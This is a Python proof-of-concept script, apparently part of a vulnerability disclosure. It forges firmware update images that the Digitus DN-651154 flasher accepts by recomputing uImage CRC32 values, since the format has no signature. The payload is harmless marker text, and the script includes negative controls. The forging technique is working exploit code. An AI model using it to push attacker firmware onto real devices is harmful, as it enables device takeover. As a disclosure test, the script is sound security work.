#!/usr/bin/env python3
"""B06-26 Digitus DN-651154 V3.0.6.1 - forge update images that satisfy every check in
the vendor flasher /runos/bin/runos_upgrade (uImage magic + model name + length + CRC32).

usage: python3 -I forge.py <vendor.trx> <out_dir>

  attacker-image.trx            from scratch: 64-byte uImage header + 2 MiB attacker data
                                (no vendor code at all), name S2100_4GP_2F_V1, CRC32 restamped
  attacker-image-othermodel.trx same, but ih_name = OTHER_MODEL_X (shows the model gate is skipped)
  vendor-corrupted.trx          vendor image with ONE payload byte flipped and NOT restamped
                                (negative control: the CRC32 check itself works)
  attacker-image-small.trx      valid CRC but 1 MiB, below the 0x200040 floor of runos_upgrade
                                (negative control: the size check works)

There is no key, signature or secret anywhere in the format: ih_hcrc = CRC32 of the 64-byte
header with the hcrc field zeroed, ih_dcrc = CRC32 of the payload (plain zlib crc32).
"""
import struct, sys, zlib
from pathlib import Path

vendor = Path(sys.argv[1]).read_bytes()
out = Path(sys.argv[2]); out.mkdir(parents=True, exist_ok=True)

def uimage(name, payload):
    """Build a legacy uImage exactly the way runos_upgrade validates it."""
    assert len(name) < 32
    hdr = struct.pack('>7I', 0x27051956, 0, 0, len(payload), 0x80000000, 0x8028a2a0, zlib.crc32(payload))
    hdr += struct.pack('>4B', 5, 1, 0, 0)        # os=Linux, arch=MIPS, type=kernel, comp=none
    hdr += name.encode().ljust(32, b'\0')
    assert len(hdr) == 64
    hcrc = zlib.crc32(hdr[:4] + bytes(4) + hdr[8:])
    return hdr[:4] + struct.pack('>I', hcrc) + hdr[8:] + payload

# runos_upgrade rejects files smaller than 0x200040 bytes (64-byte header + 2 MiB)
marker = (b'*** B06-26 PoC: ATTACKER-CONTROLLED FIRMWARE IMAGE - not built by Digitus ***\n'
          b'*** accepted by runos_upgrade because the format has no signature, only CRC32 ***\n')
payload = marker + (b'ATTACKER-PAYLOAD-' * 200000)[:0x200000 - len(marker)]
assert len(payload) == 0x200000

(out / 'attacker-image.trx').write_bytes(uimage('S2100_4GP_2F_V1', payload))
(out / 'attacker-image-othermodel.trx').write_bytes(uimage('OTHER_MODEL_X', payload))
(out / 'attacker-image-small.trx').write_bytes(uimage('S2100_4GP_2F_V1', payload[:0x100000]))

# negative control: flip one byte of the vendor payload (inside the LZMA kernel), keep old CRC
bad = bytearray(vendor); bad[0x4000] ^= 0xff
(out / 'vendor-corrupted.trx').write_bytes(bad)

for p in sorted(out.glob('*.trx')):
    d = p.read_bytes()
    m, hc, _, sz, _, _, dc = struct.unpack('>7I', d[:28])
    body = d[64:]
    print('%-32s %8d bytes  magic=%08x  name=%-16s ih_size=%d  header CRC %s  body CRC %s' % (
        p.name, len(d), m, d[32:64].split(b'\0')[0].decode(), sz,
        'OK' if zlib.crc32(d[:4] + bytes(4) + d[8:64]) == hc else 'BAD',
        'OK' if len(body) == sz and zlib.crc32(body) == dc else 'BAD'))
